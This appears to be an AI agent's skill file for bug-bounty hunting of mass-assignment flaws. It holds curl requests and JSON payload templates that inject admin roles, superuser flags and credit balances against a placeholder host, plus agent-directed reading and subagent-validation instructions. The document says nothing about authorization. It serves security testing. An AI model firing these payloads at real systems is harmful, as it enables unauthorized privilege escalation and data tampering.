---
name: hunt-mass-assignment
description: Hunt Mass Assignment — extra field injection in JSON/XML bodies, ORM parameter binding bypass, admin flag escalation, framework-specific (Rails/Django/Laravel). High when privilege escalation or data tampering. Use when testing API endpoints that accept JSON/XML bodies.
sources: hackerone_public
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-MASS-ASSIGNMENT — Mass Assignment / Auto-Binding

## Crown Jewel Targets

Mass Assignment is High-Critical when it escalates privileges or modifies sensitive data.

- **User registration** — add `role=admin`, `isAdmin=true`, `account_type=premium`
- **Profile update** — add `credit=1000`, `balance=99999`, `tokens=unlimited`
- **API resource creation** — add `owner_id=attacker`, `public=true`, `shared_with=everyone`
- **Password reset** — add `reset_token=attacker_token`
- **OAuth app creation** — add `scope=admin`, `access_level=write`

## Attack Surface Signals

```
API endpoints accepting JSON/XML bodies: POST /api/users, PUT /api/profile
Framework signatures:
  Rails: accepts_nested_attributes_for, attr_accessible/attr_protected
  Django: ModelForm, serializer.is_valid()
  Laravel: $fillable/$guarded, Model::create()
  Spring: @ModelAttribute, @RequestBody with entity binding
  ASP.NET: Model binding with public setters
```

## Step-by-Step Hunting Methodology

### Phase 1 — Discover Parameters

```bash
# Create a legitimate request, capture all fields
curl -X POST https://target.com/api/users \
  -H "Content-Type: application/json" \
  -d '{"name":"test","email":"test@test.com"}'

# Common extra fields to test
# - role, roles, admin, isAdmin, is_admin
# - permission, permissions, scope, scopes
# - plan, tier, account_type, membership
# - balance, credit, points, tokens
# - verified, isVerified, email_verified, is_active
# - owner, owner_id, user_id
# - api_key, token, secret
```

### Phase 2 — Test Extra Fields

```bash
# Try adding admin role to registration
curl -X POST https://target.com/api/users \
  -H "Content-Type: application/json" \
  -d '{"name":"attacker","email":"attacker@test.com","role":"admin"}'

# Try adding credits
curl -X PUT https://target.com/api/profile \
  -H "Content-Type: application/json" \
  -d '{"name":"attacker","credit":99999}'

# Try nested attributes (Rails)
curl -X PUT https://target.com/api/users/1 \
  -H "Content-Type: application/json" \
  -d '{"name":"attacker","role_attributes":{"admin":true}}'
```

### Phase 3 — Framework-Specific Tests

```json
// Rails — nested attributes
{"user":{"name":"hacker","role_attributes":{"admin":true}}}

// Django — try all common user model fields
{"username":"hacker","is_staff":true,"is_superuser":true}

// Laravel — try guarded fields
{"name":"hacker","is_admin":true}

// Spring — try embedded entities
{"name":"hacker","role":{"name":"ROLE_ADMIN"}}
```

## Payload Templates

```json
// User creation
{"name":"hacker","email":"hacker@test.com","role":"admin","isAdmin":true,"verified":true}

// Profile update
{"credit":99999,"tokens":9999,"plan":"enterprise"}

// Nested attributes
{"user":{"name":"hacker","profile_attributes":{"admin":true}}}
```

## Common Root Causes

- ORM auto-binding maps all request body fields to entity properties
- `attr_protected` (Rails) blacklists are incomplete — missed fields are assignable
- `$guarded` (Laravel) set empty means all fields are mass-assignable
- `@ModelAttribute` (Spring) binds all request params to the model
- API documentation doesn't list all available fields, hiding sensitive ones

## Gate 0 Validation

- [ ] Have I found a field that should not be user-settable?
- [ ] Did the server accept the extra field without error?
- [ ] Did the extra field take effect (role changed, credit added)?

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (URL, parameters, request/response, payload) to the subagent.
2. The subagent must independently reproduce the PoC — not just restate the hypothesis.
3. If blind/OOB is required, the subagent must start an interactsh listener and demonstrate out-of-band callback before the finding is logged.
4. Only after validation succeeds, capture evidence, assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


